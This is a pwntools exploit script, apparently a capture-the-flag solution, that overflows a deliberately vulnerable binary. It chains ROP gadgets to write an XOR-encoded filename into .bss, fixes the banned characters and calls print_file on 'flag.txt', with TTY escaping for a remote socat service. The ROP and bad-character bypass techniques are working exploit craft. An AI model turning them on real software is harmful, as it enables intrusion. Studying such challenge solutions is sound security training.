#!/usr/bin/env python3
from pwn import *

context.binary = elf = ELF("./vuln", checksec=False)
context.log_level = "info"

HOST = "13.127.119.28"
PORT = 1338

BAD = b"xga."


def clean(x: bytes):
    bad = [b for b in x if b in BAD]
    if bad:
        raise ValueError(f"payload contains banned bytes: {[hex(b) for b in bad]}")


def p64c(x: int) -> bytes:
    y = p64(x)
    clean(y)
    return y


# Escape bytes that are interpreted by remote socat PTY.
# Important: only use this for REMOTE, not local process().
TTY_SPECIAL = {
    0x03,  # Ctrl-C
    0x04,  # Ctrl-D
    0x0f,  # Ctrl-O
    0x11,  # Ctrl-Q
    0x12,  # Ctrl-R
    0x13,  # Ctrl-S
    0x15,  # Ctrl-U
    0x16,  # Ctrl-V
    0x17,  # Ctrl-W
    0x1a,  # Ctrl-Z
    0x1c,  # Ctrl-\
    0x7f,  # Delete/backspace
}


def tty_escape(payload: bytes) -> bytes:
    out = bytearray()
    for b in payload:
        if b in TTY_SPECIAL:
            out.append(0x16)  # Ctrl-V quotes the next byte in PTY canonical mode
        out.append(b)
    return bytes(out)


if args.REMOTE:
    io = remote(HOST, PORT)
else:
    io = process("./vuln")


offset = 0x58

# Challenge gadgets
pop_r12_r13_r14_r15 = elf.symbols["gadget_pop_r12_r13_r14_r15_ret"]
pop_r14_r15 = elf.symbols["gadget_pop_r14_r15_ret"]
mov_r13_r12 = elf.symbols["gadget_mov_r13_r12_ret"]
xor_r15_r14b = elf.symbols["gadget_xor_r15_r14b_ret"]
pop_rdi = elf.symbols["gadget_pop_rdi_ret"]
ret = elf.symbols["gadget_ret"]

# Writable address
bss = elf.bss() + 0x400

log.info(f"pop_r12_r13_r14_r15 = {hex(pop_r12_r13_r14_r15)}")
log.info(f"pop_r14_r15          = {hex(pop_r14_r15)}")
log.info(f"mov_r13_r12          = {hex(mov_r13_r12)}")
log.info(f"xor_r15_r14b         = {hex(xor_r15_r14b)}")
log.info(f"pop_rdi              = {hex(pop_rdi)}")
log.info(f"ret                  = {hex(ret)}")
log.info(f"bss                  = {hex(bss)}")
log.info(f"print_file@plt       = {hex(elf.plt['print_file'])}")

# Need final string:
#   flag.txt\x00
#
# Banned chars:
#   x g a .
#
# Send encoded clean string:
#   fl`f/tzt
#
# Patch using XOR:
#   ` ^ 1 = a
#   f ^ 1 = g
#   / ^ 1 = .
#   z ^ 2 = x
encoded = b"fl`f/tzt"
clean(encoded)

rop = b""

# Write encoded filename into .bss:
# gadget_pop_r12_r13_r14_r15_ret:
#   pop r12
#   pop r13
#   pop r14
#   pop r15
#   ret
#
# gadget_mov_r13_r12_ret:
#   mov qword ptr [r13], r12
#   ret
rop += p64c(pop_r12_r13_r14_r15)
rop += encoded
rop += p64c(bss)
rop += p64c(0)
rop += p64c(0)
rop += p64c(mov_r13_r12)

# Patch .bss into "flag.txt"
patches = [
    (bss + 2, 1),  # ` -> a
    (bss + 3, 1),  # f -> g
    (bss + 4, 1),  # / -> .
    (bss + 6, 2),  # z -> x
]

for addr, key in patches:
    rop += p64c(pop_r14_r15)
    rop += p64c(key)
    rop += p64c(addr)
    rop += p64c(xor_r15_r14b)

# print_file("flag.txt")
rop += p64c(pop_rdi)
rop += p64c(bss)

# Stack alignment before calling PLT/libc-backed function
rop += p64c(ret)

rop += p64c(elf.plt["print_file"])

payload = flat(
    b"A" * offset,
    rop
)

clean(payload)

log.info(f"raw payload length = {len(payload)}")

if args.REMOTE:
    payload = tty_escape(payload)
    log.info(f"tty-escaped payload length = {len(payload)}")

io.sendlineafter(b"Input: ", payload)
io.interactive()